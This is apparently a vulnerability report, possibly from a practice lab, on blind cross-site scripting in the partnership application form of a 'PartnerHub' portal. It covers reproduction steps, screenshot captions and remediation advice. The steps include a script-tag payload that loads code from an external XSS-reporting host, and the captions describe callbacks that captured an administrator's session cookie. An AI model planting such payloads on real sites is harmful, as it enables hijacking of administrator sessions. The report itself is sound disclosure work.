## Title
Blind XSS - PartnerHub Partner Portal
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://partnerhub.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the partnership application flow. Submitted payloads execute when the application is opened in the admin panel and send callbacks to an XSS reporting service.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit https://partnerhub.pwnedbox.site/ and click **Apply to partner**.
2. Enter the following payload in **What do you offer?**, **Relevant experience**, and **What would you like to achieve together?**:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Complete the remaining required fields, accept the confirmation, and click **Submit application**.
4. Sign in to the admin panel and open the submitted application.
5. Check the XSS reporting dashboard for callbacks from the admin application page.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. PartnerHub homepage with the **Apply to partner** button.

<img width="1920" height="966" alt="1" src="https://github.com/user-attachments/assets/53ba8416-d8af-4db9-9c1f-dd6a9435c32d" />

2. Application form containing the payload in three partnership fields.

<img width="1920" height="969" alt="2" src="https://github.com/user-attachments/assets/44761e48-4675-4bfb-a1c4-90f8a3157b67" />

3. Confirmation that the application was received.

<img width="1920" height="969" alt="3" src="https://github.com/user-attachments/assets/8d2e55ff-61a6-4657-9a83-4584b6ee9cd2" />

4. Application tracking page showing its status.

<img width="1920" height="964" alt="4" src="https://github.com/user-attachments/assets/e60c9204-01f1-4b4e-92a3-dab8f08f96ca" />

5. Admin sign-in page.

<img width="1920" height="971" alt="5" src="https://github.com/user-attachments/assets/9616daae-d3c5-4272-88d5-3f505aed3af8" />

6. Submitted application listed in the admin panel.

<img width="1920" height="969" alt="6" src="https://github.com/user-attachments/assets/77fec9db-6ba9-4e40-80ee-39f01a38cd65" />

7. Application details displayed in the admin panel.

<img width="1920" height="964" alt="7" src="https://github.com/user-attachments/assets/34994fc0-c99b-4850-b40a-ab2413a35365" />

8. XSS reporting dashboard showing callbacks from the application page.

<img width="1920" height="970" alt="8" src="https://github.com/user-attachments/assets/d3c6a84f-b1c5-4051-89a1-2063e4ebe5bc" />

9. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="974" alt="9" src="https://github.com/user-attachments/assets/6bb7faf8-b95c-4250-8b1f-cf02b4ec763f" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can submit an application containing JavaScript that executes in an administrator’s browser. The script can access JavaScript-readable cookies, including the captured session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to application fields displayed in the admin panel.
2. Render user-supplied content as text rather than HTML.
3. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
4. Implement a restrictive Content Security Policy as an additional layer of protection.
